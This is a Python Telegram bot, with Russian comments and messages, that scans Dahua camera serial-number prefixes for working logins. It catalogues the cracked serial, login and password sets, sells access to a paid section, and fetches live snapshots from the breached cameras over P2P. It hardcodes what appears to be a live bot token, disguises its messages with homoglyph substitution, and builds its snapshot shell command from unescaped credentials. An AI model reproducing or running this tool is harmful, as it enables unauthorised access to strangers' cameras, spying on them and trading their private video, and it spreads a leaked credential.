import asyncio
import csv
import os
import re
import uuid
import sqlite3
import subprocess
from pathlib import Path
from typing import Optional, Tuple
from datetime import datetime

from aiogram import Bot, Dispatcher, F, types
from aiogram.filters import CommandStart
from aiogram.types import (
    FSInputFile, InlineKeyboardMarkup, InlineKeyboardButton,
    CallbackQuery, Message
)
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup

# --- НАСТРОЙКИ ---
BOT_TOKEN = os.environ.get("BOT_TOKEN", "8329170006:AAGbN8hH-9E3vu5XAN0M0H1r_w_jvEbHwsE")
ADMIN_ID = 8804163477
WATERMARK = "@oxyaesl"

# --- ПУТИ ---
BASTIONNE_PATH = "/app/bastionne_new/bastionne-main/bastionne"
P2P_DIR = "/usr/lib/node_modules/dahua-p2p"

RESULTS_ROOT = Path("results")
RESULTS_ROOT.mkdir(exist_ok=True)
DB_PATH = "vrenver_admin_v9.db"

ADMIN_PAGE_SIZE = 8
CATALOG_PAGE_SIZE = 10
PAID_ENTRY_PRICE = 25

bot = Bot(token=BOT_TOKEN)
dp = Dispatcher()

active_scans = {}

class AdminStates(StatesGroup):
    waiting_for_cams_file = State()
    waiting_for_price_for_upload = State()
    waiting_for_cam_price = State()

class ScanStates(StatesGroup):
    waiting_for_scan_file = State()

# --- БАЗА ДАННЫХ ---
def init_db():
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS users (user_id INTEGER PRIMARY KEY, username TEXT, sub_until TEXT, trial_used INTEGER DEFAULT 0, is_banned INTEGER DEFAULT 0)''')
    c.execute('''CREATE TABLE IF NOT EXISTS catalog (
        id INTEGER PRIMARY KEY AUTOINCREMENT, sn TEXT, login TEXT, password TEXT,
        is_paid INTEGER DEFAULT 0, price INTEGER DEFAULT 15, title TEXT
    )''')
    c.execute('''CREATE TABLE IF NOT EXISTS purchases (user_id INTEGER, cam_id INTEGER, PRIMARY KEY (user_id, cam_id))''')
    c.execute('''CREATE TABLE IF NOT EXISTS paid_access (user_id INTEGER PRIMARY KEY, granted_at TEXT)''')
    conn.commit()
    conn.close()

def update_user(user_id, username):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("INSERT OR IGNORE INTO users (user_id, username) VALUES (?, ?)", (user_id, username))
    conn.commit()
    conn.close()

def is_banned(user_id):
    if user_id == ADMIN_ID: return False
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT is_banned FROM users WHERE user_id=?", (user_id,))
    res = c.fetchone()
    conn.close()
    return bool(res and res[0] == 1)

def has_paid_access(user_id) -> bool:
    if user_id == ADMIN_ID: return True
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT 1 FROM paid_access WHERE user_id=?", (user_id,))
    res = c.fetchone()
    conn.close()
    return res is not None

def grant_paid_access(user_id):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("INSERT OR IGNORE INTO paid_access (user_id, granted_at) VALUES (?, ?)", (user_id, datetime.utcnow().isoformat()))
    conn.commit()
    conn.close()

# --- ОБФУСКАЦИЯ ---
OBFUSCATION_MAP = {
    'а': 'α', 'б': 'ß', 'в': 'β', 'г': 'г', 'д': 'δ', 'е': 'ε', 'ё': 'ë', 'ж': 'ж', 'з': '3', 'и': 'υ', 'й': 'й', 'к': 'κ', 'л': 'λ', 'м': 'м', 'н': 'η', 'о': 'ø', 'п': 'π', 'р': 'ρ', 'с': 'ς', 'т': 'τ', 'у': 'γ', 'ф': 'φ', 'х': 'χ', 'ц': 'ц', 'ч': 'ч', 'ш': 'ω', 'щ': 'щ', 'ъ': 'ъ', 'ы': 'ы', 'ь': 'ь', 'э': 'э', 'ю': 'ю', 'я': 'я',
    'a': 'α', 'b': 'ß', 'c': 'ς', 'd': 'δ', 'e': 'ε', 'f': 'ƒ', 'g': 'g', 'h': 'h', 'i': 'ι', 'j': 'j', 'k': 'κ', 'l': 'λ', 'm': 'м', 'n': 'η', 'o': 'ø', 'p': 'ρ', 'q': 'q', 'r': 'r', 's': 's', 't': 'τ', 'u': 'υ', 'v': 'v', 'w': 'ω', 'x': 'χ', 'y': 'γ', 'z': 'z'
}

def obf(text: str) -> str:
    return "".join(OBFUSCATION_MAP.get(c.lower(), c) for c in text)

# --- СКРИНШОТ ---
async def take_screenshot_p2p(sn: str, login: str, password: str) -> Tuple[Optional[str], str]:
    img_path = RESULTS_ROOT / f"cam_{uuid.uuid4().hex[:6]}.jpg"
    cmd = f'cd {P2P_DIR} && npx dahua-p2p snapshot {sn} -u "{login}" -p "{password}" -o "{img_path}"'
    try:
        proc = await asyncio.create_subprocess_shell(cmd, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE)
        await asyncio.wait_for(proc.wait(), timeout=35)
    except asyncio.TimeoutError:
        try: proc.kill()
        except: pass
        return None, "Таймаут (35 сек)"
    except Exception as e:
        return None, f"Ошибка P2P: {e}"

    if img_path.exists() and img_path.stat().st_size > 1000:
        return str(img_path), "OK"
    if img_path.exists():
        try: os.remove(img_path)
        except: pass
    
    err_out = ""
    if proc.stderr:
        try: err_out = (await proc.stderr.read()).decode('utf-8')[:200]
        except: pass
    return None, f"Офлайн/Ошибка: {err_out}"

# --- СКАНЕР ---
def make_progress_bar(percent, length=10):
    filled = int(length * percent // 100)
    return '█' * filled + '░' * (length - filled)

async def execute_scan(chat_id: int, prefixes: list[str], user_id: int):
    total_prefixes = len(prefixes)
    run_id = uuid.uuid4().hex[:8]
    user_dir = RESULTS_ROOT / f"user_{user_id}"
    user_dir.mkdir(parents=True, exist_ok=True)
    out_dir = user_dir / run_id
    out_dir.mkdir(parents=True, exist_ok=True)

    # Запуск с флагом -f (свежий старт) и --plain (без меню)
    cmd = [BASTIONNE_PATH, "-i", ",".join(prefixes), "-o", str(out_dir), "-f", "--plain", "-t", "50"]
    
    try:
        proc = await asyncio.create_subprocess_exec(*cmd, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE)
        active_scans[user_id] = proc
    except Exception as e:
        return await bot.send_message(chat_id, obf(f"Ошибка запуска сканера: {e}"))

    msg = await bot.send_message(chat_id, obf("Скан запущен..."))
    stop_kb = InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text=obf("🛑 Остановить скан"), callback_data="stop_scan")]])
    
    actual_csv = out_dir / "results.csv"
    processed_prefixes = 0
    found_count = 0

    while proc.returncode is None:
        await asyncio.sleep(2)
        
        if actual_csv.exists():
            try:
                with actual_csv.open("r", encoding="utf-8", errors="replace") as f:
                    lines = f.readlines()
                    found_count = max(0, len(lines) - 1)
            except: pass
        else:
            txt_files = list(out_dir.glob("*.txt"))
            if txt_files:
                try:
                    with txt_files[0].open("r", encoding="utf-8", errors="replace") as f:
                        lines = f.readlines()
                        found_count = len([l for l in lines if "S/N:" in l or "SN:" in l or "Credentials:" in l])
                except: pass

        processed_prefixes += 1
        if processed_prefixes > total_prefixes:
            processed_prefixes = total_prefixes
            
        percent = int((processed_prefixes / total_prefixes) * 100)
        if percent > 95: percent = 95
        
        bar = make_progress_bar(percent)
        text = (f"⏳ **Скан в процессе...**\n\n"
                f"`[{bar}]` {percent}%\n\n"
                f"✅ Найдено камер: {found_count}\n"
                f"📊 Обработано префиксов: {processed_prefixes} / {total_prefixes}")
        
        try: await msg.edit_text(obf(text), reply_markup=stop_kb, parse_mode="Markdown")
        except: pass
            
        try: await asyncio.wait_for(proc.wait(), timeout=0.1)
        except asyncio.TimeoutError: pass

    if user_id in active_scans: del active_scans[user_id]

    final_txt_path = out_dir / "scan_results.txt"
    txt_files = list(out_dir.glob("*.txt"))
    
    if txt_files:
        final_txt_path = txt_files[0]
    elif actual_csv.exists() and actual_csv.stat().st_size > 0:
        rows = []
        try:
            with actual_csv.open("r", encoding="utf-8", errors="replace") as f:
                for row in csv.reader(f):
                    if len(row) >= 3:
                        rows.append({"serial": row[0].strip(), "login": row[1].strip(), "password": row[2].strip()})
        except: pass

        if rows:
            with final_txt_path.open("w", encoding="utf-8") as f:
                f.write(f"=== НАЙДЕНО КАМЕР: {len(rows)} | {WATERMARK} ===\n\n")
                for rec in rows:
                    f.write(f"S/N: {rec['serial']}\nLogin: {rec['login']}\nPass: {rec['password']}\n{'-'*30}\n")

    if final_txt_path.exists() and final_txt_path.stat().st_size > 0:
        bar = make_progress_bar(100)
        await msg.edit_text(obf(f"✅ **Скан завершен!**\n\n`[{bar}]` 100%\n\nНайдено камер: {found_count}"), reply_markup=None)
        await bot.send_document(chat_id, FSInputFile(final_txt_path), caption=obf(f"Результаты скана | {WATERMARK}"))
    else:
        await msg.edit_text(obf("Скан завершен. Ничего не найдено."), reply_markup=None)

@dp.callback_query(F.data == "stop_scan")
async def stop_scan_cb(call: CallbackQuery):
    user_id = call.from_user.id
    if user_id in active_scans:
        proc = active_scans[user_id]
        try:
            proc.kill()
            del active_scans[user_id]
            await call.message.edit_text(obf("🛑 Скан принудительно остановлен."), reply_markup=None)
            await call.answer(obf("Остановлено."))
        except Exception as e:
            await call.answer(obf(f"Ошибка при остановке: {e}"), show_alert=True)
    else:
        await call.answer(obf("Активный скан не найден."), show_alert=True)

# --- КЛАВИАТУРЫ ---
def get_stats() -> str:
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT COUNT(*) FROM catalog WHERE is_paid=0")
    free_count = c.fetchone()[0]
    c.execute("SELECT COUNT(*) FROM catalog WHERE is_paid=1")
    paid_count = c.fetchone()[0]
    conn.close()
    return obf(f"Бесплатных: {free_count}\nПлатных: {paid_count}")

def main_menu_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=obf("Запустить скан"), callback_data="start_scan")],
        [InlineKeyboardButton(text=obf("Каталог камер"), callback_data="catalog_menu")],
        [InlineKeyboardButton(text=obf("Админ-панель"), callback_data="admin_menu")]
    ])

def admin_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=obf("Загрузить .txt"), callback_data="admin_upload_cams")],
        [InlineKeyboardButton(text=obf("Список камер"), callback_data="admin_cams_page_0")],
        [InlineKeyboardButton(text=obf("В меню"), callback_data="main_menu")]
    ])

# --- ХЭНДЛЕРЫ ---
@dp.message(CommandStart())
async def cmd_start(message: types.Message):
    update_user(message.from_user.id, message.from_user.username or "unknown")
    text = obf(f"Добро пожаловать!\n\n{get_stats()}")
    await message.answer(text, reply_markup=main_menu_kb())

@dp.callback_query(F.data == "main_menu")
async def back_to_menu(call: CallbackQuery, state: FSMContext):
    await state.clear()
    text = obf(f"Главное меню\n\n{get_stats()}")
    await call.message.edit_text(text, reply_markup=main_menu_kb())

# --- АДМИН ПАНЕЛЬ ---
@dp.callback_query(F.data == "admin_menu")
async def admin_menu(call: CallbackQuery, state: FSMContext):
    if call.from_user.id != ADMIN_ID: return await call.answer(obf("Нет доступа"), show_alert=True)
    await state.clear()
    await call.message.edit_text(obf("Админ-панель"), reply_markup=admin_kb())

@dp.callback_query(F.data == "admin_upload_cams")
async def admin_upload_cams(call: CallbackQuery, state: FSMContext):
    if call.from_user.id != ADMIN_ID: return
    await state.clear()
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=obf("🆓 В бесплатные"), callback_data="upload_target_free")],
        [InlineKeyboardButton(text=obf("💎 В платные"), callback_data="upload_target_paid")],
        [InlineKeyboardButton(text=obf("Назад"), callback_data="admin_menu")]
    ])
    await call.message.edit_text(obf("Куда добавляем камеры?"), reply_markup=kb)

@dp.callback_query(F.data == "upload_target_free")
async def upload_target_free(call: CallbackQuery, state: FSMContext):
    if call.from_user.id != ADMIN_ID: return
    await state.update_data(target_is_paid=0, target_price=0)
    await call.message.edit_text(obf("Отправь .txt файл с камерами (в бесплатные)."))
    await state.set_state(AdminStates.waiting_for_cams_file)

@dp.callback_query(F.data == "upload_target_paid")
async def upload_target_paid(call: CallbackQuery, state: FSMContext):
    if call.from_user.id != ADMIN_ID: return
    await state.update_data(target_is_paid=1, target_price=PAID_ENTRY_PRICE)
    await call.message.edit_text(obf("Отправь .txt файл с камерами (в платные)."))
    await state.set_state(AdminStates.waiting_for_cams_file)

@dp.message(AdminStates.waiting_for_cams_file, F.document)
async def handle_cams_file(message: types.Message, state: FSMContext):
    if message.from_user.id != ADMIN_ID: return
    data = await state.get_data()
    is_paid = data.get("target_is_paid", 0)
    price = data.get("target_price", 0)
    await state.clear()

    file_id = message.document.file_id
    tg_file = await bot.get_file(file_id)
    local_path = RESULTS_ROOT / f"upload_{uuid.uuid4().hex[:8]}.txt"
    await bot.download_file(tg_file.file_path, local_path)
    try:
        raw = local_path.read_text(encoding="utf-8", errors="replace").splitlines()
    finally:
        local_path.unlink(missing_ok=True)

    added = 0
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    for line in raw:
        if not line.strip(): continue
        match = re.search(r'Credentials:\s*([^:|]+):([^|\s]+)\s*\|\s*S/N:\s*([A-Za-z0-9]+)', line)
        if match:
            c.execute("INSERT INTO catalog (sn, login, password, is_paid, price, title) VALUES (?, ?, ?, ?, ?, ?)", 
                      (match.group(3).strip(), match.group(1).strip(), match.group(2).strip(), is_paid, price, match.group(3).strip()))
            added += 1
    conn.commit()
    conn.close()
    kind = "платные 💎" if is_paid else "бесплатные 🆓"
    await message.answer(obf(f"Загружено {added} камер в {kind}."), reply_markup=admin_kb())

@dp.callback_query(F.data.startswith("admin_cams_page_"))
async def admin_cams_page(call: CallbackQuery):
    if call.from_user.id != ADMIN_ID: return
    page = int(call.data.split("_")[3])
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT COUNT(*) FROM catalog")
    total = c.fetchone()[0]
    c.execute("SELECT id, sn, is_paid, price FROM catalog ORDER BY id LIMIT ? OFFSET ?", (ADMIN_PAGE_SIZE, page * ADMIN_PAGE_SIZE))
    cams = c.fetchall()
    conn.close()

    if total == 0: return await call.message.edit_text(obf("Каталог пуст."), reply_markup=admin_kb())
    kb = InlineKeyboardMarkup(inline_keyboard=[])
    for cam_id, sn, is_paid, price in cams:
        status = f"💎 {price}⭐" if is_paid else "🆓"
        kb.inline_keyboard.append([InlineKeyboardButton(text=f"{sn} | {status}", callback_data=f"admin_cam_info_{cam_id}")])

    nav = []
    if page > 0: nav.append(InlineKeyboardButton(text="⬅️ Назад", callback_data=f"admin_cams_page_{page-1}"))
    if (page + 1) * ADMIN_PAGE_SIZE < total: nav.append(InlineKeyboardButton(text="Вперед ➡️", callback_data=f"admin_cams_page_{page+1}"))
    if nav: kb.inline_keyboard.append(nav)
    total_pages = (total + ADMIN_PAGE_SIZE - 1) // ADMIN_PAGE_SIZE
    kb.inline_keyboard.append([InlineKeyboardButton(text=obf("В админ-меню"), callback_data="admin_menu")])
    await call.message.edit_text(obf(f"Список камер (Стр. {page+1}/{total_pages}):"), reply_markup=kb)

@dp.callback_query(F.data.startswith("admin_cam_info_"))
async def admin_cam_info(call: CallbackQuery):
    if call.from_user.id != ADMIN_ID: return
    cam_id = int(call.data.split("_")[3])
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT sn, login, password, is_paid, price FROM catalog WHERE id=?", (cam_id,))
    cam = c.fetchone()
    conn.close()
    if not cam: return await call.answer(obf("Не найдена"), show_alert=True)
    sn, login, password, is_paid, price = cam
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=obf(f"Сделать {'бесплатной 🆓' if is_paid else 'платной 💎'}"), callback_data=f"admin_toggle_paid_{cam_id}")],
        [InlineKeyboardButton(text=obf("Удалить камеру 🗑"), callback_data=f"admin_delete_cam_{cam_id}")],
        [InlineKeyboardButton(text=obf("Назад к списку"), callback_data="admin_cams_page_0")]
    ])
    await call.message.edit_text(f"📸 **{sn}**\nЛогин: {login}\nПароль: {password}\nСтатус: {'💎 Платная' if is_paid else '🆓 Бесплатная'}", reply_markup=kb, parse_mode="Markdown")

@dp.callback_query(F.data.startswith("admin_toggle_paid_"))
async def admin_toggle_paid(call: CallbackQuery):
    if call.from_user.id != ADMIN_ID: return
    cam_id = int(call.data.split("_")[3])
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT is_paid FROM catalog WHERE id=?", (cam_id,))
    current = c.fetchone()[0]
    new_status = 0 if current else 1
    price = PAID_ENTRY_PRICE if new_status else 0
    c.execute("UPDATE catalog SET is_paid=?, price=? WHERE id=?", (new_status, price, cam_id))
    conn.commit()
    conn.close()
    await admin_cam_info(call)

@dp.callback_query(F.data.startswith("admin_delete_cam_"))
async def admin_delete_cam(call: CallbackQuery):
    if call.from_user.id != ADMIN_ID: return
    cam_id = int(call.data.split("_")[3])
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("DELETE FROM catalog WHERE id=?", (cam_id,))
    c.execute("DELETE FROM purchases WHERE cam_id=?", (cam_id,))
    conn.commit()
    conn.close()
    await call.message.edit_text(obf("Камера удалена."), reply_markup=admin_kb())

# --- КАТАЛОГ ---
@dp.callback_query(F.data == "catalog_menu")
async def catalog_menu(call: CallbackQuery):
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=obf("🆓 Бесплатные"), callback_data="catalog_free_0")],
        [InlineKeyboardButton(text=obf(f"💎 Платные ({PAID_ENTRY_PRICE}⭐)"), callback_data="catalog_paid_0")],
        [InlineKeyboardButton(text=obf("Назад"), callback_data="main_menu")]
    ])
    await call.message.edit_text(obf("Каталог камер — выбери раздел:"), reply_markup=kb)

async def render_catalog_section(call: CallbackQuery, is_paid: int, page: int):
    user_id = call.from_user.id
    if is_paid and not has_paid_access(user_id):
        text = (f"💎 **Платный раздел**\n\nРазовый вход — **{PAID_ENTRY_PRICE} ⭐** навсегда.\n"
                f"Раздел пополняется ежедневно.\n\nОплати {PAID_ENTRY_PRICE} звёзд админу {WATERMARK} и нажми «Я оплатил».")
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text=obf("Я оплатил"), callback_data="paid_pay_confirm")],
            [InlineKeyboardButton(text=obf("Назад"), callback_data="catalog_menu")]
        ])
        return await call.message.edit_text(text, reply_markup=kb, parse_mode="Markdown")

    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT COUNT(*) FROM catalog WHERE is_paid=?", (is_paid,))
    total = c.fetchone()[0]
    c.execute("SELECT id, sn, title FROM catalog WHERE is_paid=? ORDER BY id LIMIT ? OFFSET ?", (is_paid, CATALOG_PAGE_SIZE, page * CATALOG_PAGE_SIZE))
    cams = c.fetchall()
    conn.close()
    section_name = "💎 Платные" if is_paid else "🆓 Бесплатные"

    if total == 0:
        kb = InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text=obf("Назад"), callback_data="catalog_menu")]])
        return await call.message.edit_text(obf(f"{section_name}: пусто."), reply_markup=kb)

    kb = InlineKeyboardMarkup(inline_keyboard=[])
    for cam_id, sn, title in cams:
        kb.inline_keyboard.append([InlineKeyboardButton(text=f"{title or sn}", callback_data=f"view_cam_{cam_id}")])

    nav = []
    prefix = "catalog_paid" if is_paid else "catalog_free"
    if page > 0: nav.append(InlineKeyboardButton(text="⬅️ Назад", callback_data=f"{prefix}_{page-1}"))
    if (page + 1) * CATALOG_PAGE_SIZE < total: nav.append(InlineKeyboardButton(text="Вперед ➡️", callback_data=f"{prefix}_{page+1}"))
    if nav: kb.inline_keyboard.append(nav)
    kb.inline_keyboard.append([InlineKeyboardButton(text=obf("Назад к разделам"), callback_data="catalog_menu")])
    total_pages = (total + CATALOG_PAGE_SIZE - 1) // CATALOG_PAGE_SIZE
    await call.message.edit_text(obf(f"{section_name} (Стр. {page+1}/{total_pages}, всего {total}):"), reply_markup=kb)

@dp.callback_query(F.data.startswith("catalog_free_"))
async def catalog_free(call: CallbackQuery):
    page = int(call.data.split("_")[2])
    await render_catalog_section(call, 0, page)

@dp.callback_query(F.data.startswith("catalog_paid_"))
async def catalog_paid(call: CallbackQuery):
    page = int(call.data.split("_")[2])
    await render_catalog_section(call, 1, page)

@dp.callback_query(F.data == "paid_pay_confirm")
async def paid_pay_confirm(call: CallbackQuery):
    user_id = call.from_user.id
    kb = InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text=obf("Подтвердить"), callback_data=f"admin_approve_paid_{user_id}")]])
    await bot.send_message(ADMIN_ID, f"💰 @{call.from_user.username} (id {user_id}) оплатил вход в платный раздел ({PAID_ENTRY_PRICE}⭐).", reply_markup=kb)
    await call.message.edit_text(obf("Заявка отправлена админу."), reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text=obf("В меню"), callback_data="main_menu")]]))

@dp.callback_query(F.data.startswith("admin_approve_paid_"))
async def admin_approve_paid(call: CallbackQuery):
    if call.from_user.id != ADMIN_ID: return
    user_id = int(call.data.split("_")[3])
    grant_paid_access(user_id)
    await call.message.edit_text(obf(f"Доступ к платному разделу выдан юзеру {user_id}."))
    try: await bot.send_message(user_id, obf("✅ Платный раздел открыт навсегда!"))
    except: pass

@dp.callback_query(F.data.startswith("view_cam_"))
async def view_cam(call: CallbackQuery):
    cam_id = int(call.data.split("_")[2])
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT sn, login, password, is_paid FROM catalog WHERE id=?", (cam_id,))
    cam = c.fetchone()
    conn.close()

    if not cam: return await call.answer(obf("Не найдена"), show_alert=True)
    sn, login, password, is_paid = cam

    if is_paid and not has_paid_access(call.from_user.id):
        return await call.answer(obf("Нужен доступ к платному разделу."), show_alert=True)

    msg = await call.message.edit_text(obf(f"Подключаюсь к {sn}..."))
    screenshot_path, error_msg = await take_screenshot_p2p(sn, login, password)

    if screenshot_path:
        text = f"📷 **Камера:** {sn}\n🔑 `{login}`\n🔒 `{password}`\n\n{WATERMARK}"
        await call.message.answer_photo(FSInputFile(screenshot_path), caption=text, parse_mode="Markdown")
        try: os.remove(screenshot_path)
        except: pass
        try: await msg.delete()
        except: pass
    else:
        kb = InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text=obf("Удалить проблемную камеру"), callback_data=f"admin_delete_cam_{cam_id}")]])
        await bot.send_message(ADMIN_ID, f"⚠️ @{call.from_user.username} не смог подключиться к {sn}.\nОшибка: {error_msg}", reply_markup=kb)
        back_to = "catalog_paid_0" if is_paid else "catalog_free_0"
        await msg.edit_text(obf(f"Не удалось получить скриншот.\nПричина: {error_msg}"), reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text=obf("Назад"), callback_data=back_to)]]))

# --- СКАНЕР ---
@dp.callback_query(F.data == "start_scan")
async def start_scan_cb(call: CallbackQuery, state: FSMContext):
    if is_banned(call.from_user.id): return await call.answer(obf("Забанен."), show_alert=True)
    await call.message.edit_text(obf("Отправь префиксы (текстом или файлом):"))
    await state.set_state(ScanStates.waiting_for_scan_file)

@dp.message(ScanStates.waiting_for_scan_file, F.text)
async def handle_scan_text(message: types.Message, state: FSMContext):
    await state.clear()
    prefixes = [p.strip() for p in message.text.replace(',', ' ').split() if p.strip()]
    if not prefixes: return await message.answer(obf("Нет префиксов."))
    await execute_scan(message.chat.id, prefixes, message.from_user.id)

@dp.message(ScanStates.waiting_for_scan_file, F.document)
async def handle_scan_file(message: types.Message, state: FSMContext):
    await state.clear()
    file_id = message.document.file_id
    tg_file = await bot.get_file(file_id)
    local_path = RESULTS_ROOT / f"upload_{uuid.uuid4().hex[:8]}.txt"
    await bot.download_file(tg_file.file_path, local_path)
    try: raw = local_path.read_text(encoding="utf-8", errors="replace").splitlines()
    finally: local_path.unlink(missing_ok=True)
    prefixes = [p.strip() for p in raw if p.strip() and not p.startswith("#")]
    if not prefixes: return await message.answer(obf("Нет префиксов."))
    await execute_scan(message.chat.id, prefixes, message.from_user.id)

async def main():
    init_db()
    print("Бот запущен (Admin V9)...")
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())
